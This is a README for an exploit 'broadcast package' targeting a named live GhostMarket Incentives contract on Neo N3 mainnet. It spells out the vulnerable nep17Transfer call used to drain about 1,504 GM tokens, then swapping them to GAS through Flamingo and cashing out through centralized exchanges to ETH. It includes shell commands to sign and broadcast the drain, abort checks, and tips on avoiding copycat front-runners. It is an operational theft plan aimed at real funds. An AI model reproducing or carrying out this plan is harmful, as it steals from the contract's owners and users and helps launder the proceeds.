# EX-308 GhostMarket Incentives (Neo N3) broadcast package

## Summary
- Target chain: **Neo N3 mainnet** (no chain id; Neo N3 network magic read from `getversion` at runtime).
- Vulnerable contract: `0x77ea91034026654ba85ab0042dcc43b91ac6e442` (GhostMarket Incentives).
- Asset: `0x9b049f1283515eef1d3f6ac610e1595ed25ca3e9` (GM, 8 decimals), live balance at package pin **150,427,956,327 raw = 1,504.27956327 GM**.
- Exploit: call `nep17Transfer(baseScriptHash=GM, from=Incentives, to=<recipient>, amount=balance, data="")`; it calls `GM.transfer(from,to,amount,data)` with the Incentives contract as calling script hash, satisfying `CheckWitness(from)`.
- Exit: Flamingo Router `swapTokenInForTokenOut` GM→FLM (`0xf232...`) then FLM→GAS (`0x171d...`); expected **8.70063627 GAS** (~$7.28 at Binance bid $0.837).
- Expected net after CEX off-ramp (GAS withdrawal fee, trades, USDT ERC20 withdrawal, L1 gas): **~$6.52**; minimum capital from ETH treasury **~$5.02** (Binance 5 USDT min order + L1 gas) or ~0.15 GAS if gas token already held.

## Files
- `drain.js` — read-only preflight/dry-run by default; guarded `--broadcast` builds and signs N3 transactions from env.
- `run.sh` — convenience wrapper; default dry-run.
- `submit.sh` — requires `CONFIRM_BROADCAST=YES` and `NEO_PRIVATE_KEY` in env; never prints key.
- `package.json` — npm dependency `@cityofzion/neon-js@5.10.1` (run `npm install` once; do not commit `node_modules`).
- `unsigned_tx.json` — unsigned intent template, addresses, expected outputs.

## One-time setup
```bash
cd execution-campaign/reports/EX-308-ghostmarket-incentives-n3-drain/broadcast
npm install --no-audit --no-fund
```
`npm install` creates `node_modules/` locally; it is not shipped in the package.

## Dry-run (no key, no signing, no broadcast)
```bash
export NEO_RPC_URL="http://seed1.neo.org:10332"   # or your own N3 node
./run.sh --step drain
```
Expected output:
- `NEO_PREFLIGHT` height, block hash/time, `paused:false`, `gmBalanceRaw:"150427956327"`, exact update counters/checksums.
- `DRAIN_SIM` `state:"HALT"`, `gasconsumed:"168777"`, GM `Transfer` notification.
- `DRY_RUN_OK`.
Any mismatch (paused, zero balance, update counter/checksum change, simulation fault/no Transfer) aborts.

## Broadcast steps (only with explicit confirmation)
1. Fund a fresh/controlled N3 address with ≥0.1 GAS (minimum capital route: Binance GAS/USDT min order 5 USDT, buy GAS, withdraw 0.10-0.15 GAS on NEO3 network; fee 0.05 GAS, min 0.1 GAS; or OKX N3).
2. Set env (never paste key into commands/files):
```bash
export NEO_RPC_URL="<your-or-trusted-n3-rpc>"   # no key-bearing URLs in files
export NEO_PRIVATE_KEY="<WIF-or-hex-key-from-env>"
export NEO_RECIPIENT="<your-N3-address>"        # optional if same as sender
export CONFIRM_BROADCAST=YES
```
3. Execute steps in order (each is a separate N3 transaction; state checked after each):
```bash
./submit.sh drain
./submit.sh swap1     # GM -> FLM
./submit.sh swap2     # FLM -> GAS
```
Optional send GAS to a CEX deposit address:
```bash
export CEX_GAS_ADDRESS="<your-Binance/OKX-N3-GAS-deposit-address>"
./submit.sh sendgas
```
`sendgas` leaves a 0.005 GAS fee reserve and transfers the rest to `CEX_GAS_ADDRESS`.

4. Off-ramp: deposit GAS to Binance NEO3 (free), sell GAS/USDT at market (bid depth 1,250 GAS at $0.837 at pin), withdraw USDT to Ethereum ERC20 (fee ~0.60 USDT, min 5 USDT) and swap USDT→ETH on Uniswap V3 (0.05% + L1 gas). Alternative: Arbitrum USDT withdrawal (~0.30 USDT fee) + swap/bridge to Ethereum.

## Private mempool / ordering
Neo N3 has **no Flashbots/private-mempool relay**. Transactions propagate over the public P2P network and RPC mempool. Mitigation: build and sign offline, submit directly to your own or a trusted N3 RPC/consensus node immediately before the next ~15 s block, never publish the signed hex before submission, and accept that a copycat who sees the transaction can replace the recipient. If copied/raced, the loss is limited to gas/funding (~$0.06), because no principal is locked. Do **not** pre-fund more GAS than needed.

## Rollback / failure recovery
- If `drain` succeeds but `swap1`/`swap2` fails, you still hold GM/FLM on the recipient N3 address; re-run the failed step with a fresh `NEO_RPC_URL`/deadline (the script recomputes balances/quotes each run).
- If `swap1` succeeds but `swap2` fails, you hold FLM; re-run `swap2`.
- If the drain is front-run (GM balance becomes 0), the simulation check aborts before broadcast.
- If a transaction reverts, only the N3 gas fee (~0.002-0.02 GAS) is spent.

## Expected explorer links
- Contract: `https://explorer.neo.org/contract/0x77ea91034026654ba85ab0042dcc43b91ac6e442`
- GM token: `https://explorer.neo.org/contract/0x9b049f1283515eef1d3f6ac610e1595ed25ca3e9`
- Router: `https://explorer.neo.org/contract/0xf970f4ccecd765b63732b821775dc38c25d74f23`
- Transaction: `https://explorer.neo.org/tx/<TXID>` (printed by `submit.sh` / `drain.js`).

## Abort conditions
- Incentives `isPaused == true`; update counter ≠ 5 or NEF checksum ≠ 595538273; GM update counter ≠ 4 or checksum ≠ 1749583954; GM balance 0; `nep17Transfer` not `safe=false`; simulation not HALT or no GM Transfer event; swap simulation not HALT; sender NEO_PRIVATE_KEY cannot pay system/network fee.
